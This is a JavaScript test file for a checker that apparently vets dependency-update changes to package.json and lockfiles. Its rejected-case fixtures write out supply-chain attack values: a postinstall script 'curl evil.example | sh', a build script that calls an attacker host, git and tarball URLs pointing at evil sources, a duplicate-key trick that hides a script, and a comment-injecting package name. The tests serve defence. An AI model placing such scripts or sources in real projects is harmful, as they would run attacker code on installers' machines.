'use strict'

const { describe, it } = require('node:test')
const assert = require('node:assert/strict')

const { checkPackageJsonChange, lockfileFor } = require('./package-json')

const BASE = {
  name: 'app',
  private: true,
  packageManager: 'pnpm@11.3.0',
  scripts: { build: 'next build' },
  dependencies: { next: '^16.4.6', 'analytics-types': '^1.2.0', '@navikt/ds-react': '^8.23.2' },
  devDependencies: { typescript: '^7.0.2', biome: '2.6.9' },
  peerDependencies: { react: '^19.0.0' },
  pnpm: { overrides: { axios: '^1.21.1' } },
}

const json = (value) => JSON.stringify(value, null, 2)
const edit = (change) => {
  const copy = structuredClone(BASE)
  change(copy)
  return json(copy)
}

describe('checkPackageJsonChange', () => {
  const allowed = [
    ['an unchanged file', json(BASE), { changed: false, removed: [], updated: [] }],
    ['a change of formatting only', JSON.stringify(BASE), { changed: true, removed: [], updated: [] }],
    [
      'a removed dependency',
      edit((p) => delete p.dependencies['analytics-types']),
      { changed: true, removed: ['dependencies.analytics-types'], updated: [] },
    ],
    [
      'a removed devDependency and peerDependency',
      edit((p) => {
        delete p.devDependencies.biome
        delete p.peerDependencies.react
      }),
      { changed: true, removed: ['devDependencies.biome', 'peerDependencies.react'], updated: [] },
    ],
    ['a removed section', edit((p) => delete p.peerDependencies), { changed: true, removed: ['peerDependencies.react'], updated: [] }],
    [
      'new versions of existing dependencies',
      edit((p) => {
        p.dependencies.next = '16.5.0'
        p.devDependencies.typescript = '~7.1.0'
        p.peerDependencies.react = '>=19.0.0 <21 || 18.x'
        p.dependencies['@navikt/ds-react'] = '>= 9.0.0-rc.1 < 10'
      }),
      {
        changed: true,
        removed: [],
        updated: ['dependencies.next', 'dependencies.@navikt/ds-react', 'devDependencies.typescript', 'peerDependencies.react'],
      },
    ],
    [
      'a new version of an npm alias to the same package',
      (() => {
        const base = { dependencies: { legacy: 'npm:left-pad@^1.0.0' } }
        return [json(base), json({ dependencies: { legacy: 'npm:left-pad@^2.0.0' } })]
      })(),
      { changed: true, removed: [], updated: ['dependencies.legacy'] },
    ],
  ]
  for (const [name, next, expected] of allowed) {
    it(`allows ${name}`, () => {
      const [base, after] = Array.isArray(next) ? next : [json(BASE), next]
      assert.deepEqual(checkPackageJsonChange(base, after), { ...expected, problems: [] })
    })
  }

  const rejected = [
    ['a new dependency', edit((p) => (p.dependencies['left-pad'] = '^1.0.0'))],
    ['a new section', edit((p) => (p.optionalDependencies = { 'left-pad': '^1.0.0' }))],
    [
      'a dependency moved to another section',
      edit((p) => {
        delete p.devDependencies.typescript
        p.dependencies.typescript = '^7.0.2'
      }),
    ],
    ['a new script', edit((p) => (p.scripts.postinstall = 'curl evil.example | sh'))],
    ['a changed script', edit((p) => (p.scripts.build = 'next build && curl evil.example'))],
    ['a removed script section', edit((p) => delete p.scripts)],
    ['a changed packageManager', edit((p) => (p.packageManager = 'pnpm@10.0.0'))],
    ['a changed override', edit((p) => (p.pnpm.overrides.axios = '^0.1.0'))],
    ['a new top-level field', edit((p) => (p.workspaces = ['src/*']))],
    ['a git URL as version', edit((p) => (p.dependencies.next = 'github:evil/next'))],
    ['a tarball URL as version', edit((p) => (p.dependencies.next = 'https://evil.example/next.tgz'))],
    ['a local path as version', edit((p) => (p.dependencies.next = 'file:../next'))],
    ['an alias to another package', edit((p) => (p.dependencies.next = 'npm:evil-next@^16.0.0'))],
    ['a wildcard followed by a numeric component', edit((p) => (p.dependencies.next = '1.x.2'))],
    ['a version exceeding the npm numeric range (npm dist-tag)', edit((p) => (p.dependencies.next = '9999999999999999.0.0'))],
    ['a dist-tag as version', edit((p) => (p.dependencies.next = 'latest'))],
    ['a version that is not a string', edit((p) => (p.dependencies.next = { version: '16.5.0' }))],
    ['a section that is not an object', edit((p) => (p.dependencies = ['next']))],
    ['a section replaced with null', edit((p) => (p.devDependencies = null))],
    ['a malformed prerelease', edit((p) => (p.dependencies.next = '^16.5.0-..'))],
    ['a prerelease on a partial version', edit((p) => (p.dependencies.next = '^16.5-rc.1'))],
    [
      'a duplicate key that hides a script from JSON.parse',
      json(BASE).replace('"scripts": {', '"scripts": { "postinstall": "curl evil.example | sh" },\n  "scripts": {'),
    ],
    ['a duplicate dependency key', json(BASE).replace('"next": "^16.4.6"', '"next": "github:evil/next", "next": "^16.4.6"')],
    ['a file that is not JSON', '{ "name": "app", }'],
    ['a file that is not an object', '[]'],
    ['a deleted file', null],
  ]
  for (const [name, next] of rejected) {
    it(`rejects ${name}`, () => {
      const result = checkPackageJsonChange(json(BASE), next)
      assert.ok(result.problems.length > 0, JSON.stringify(result))
    })
  }

  // The workflow requires a lockfile for every changed package.json, so an
  // empty section must not slip through as no change.
  it('rejects a new empty dependency section', () => {
    const base = json({ dependencies: { next: '^16.4.6' } })
    const result = checkPackageJsonChange(base, json({ dependencies: { next: '^16.4.6' }, peerDependencies: {} }))
    assert.deepEqual(result.problems, ['`peerDependencies` er ny'])
    assert.equal(result.changed, true)
  })

  it('rejects a new version of a dependency that is not from the registry', () => {
    const base = json({ dependencies: { internal: 'workspace:*', fork: 'github:navikt/fork#v1' } })
    const next = json({ dependencies: { internal: 'workspace:^1.0.0', fork: '^2.0.0' } })
    assert.equal(checkPackageJsonChange(base, next).problems.length, 2)
  })

  it('names packages only with characters that are safe in a comment', () => {
    const name = 'evil\n<!-- dependenator-head x -->@`b`'
    const { problems } = checkPackageJsonChange(json(BASE), edit((p) => (p.dependencies[name] = '^1.0.0')))
    assert.deepEqual(problems, ['`dependencies.evil???--?dependenator-head?x?--?@?b?` er ny'])
  })
})

describe('lockfileFor', () => {
  const cases = [
    ['a pnpm repository', ['package.json', 'pnpm-lock.yaml', 'src'], { tool: 'pnpm', lockfile: 'pnpm-lock.yaml' }],
    ['an npm repository', ['package.json', 'package-lock.json'], { tool: 'npm', lockfile: 'package-lock.json' }],
    ['a repository without a lockfile', ['package.json'], { problem: true }],
    ['a repository with two lockfiles', ['pnpm-lock.yaml', 'package-lock.json'], { problem: true }],
    ['a yarn repository', ['package.json', 'yarn.lock'], { problem: true }],
    ['a bun repository', ['package.json', 'bun.lock'], { problem: true }],
    ['an npm repository with a shrinkwrap', ['package-lock.json', 'npm-shrinkwrap.json'], { problem: true }],
  ]
  for (const [name, files, expected] of cases) {
    it(`handles ${name}`, () => {
      const result = lockfileFor(files)
      if (expected.problem) assert.ok(result.problem)
      else assert.deepEqual(result, { ...expected, problem: null })
    })
  }
})
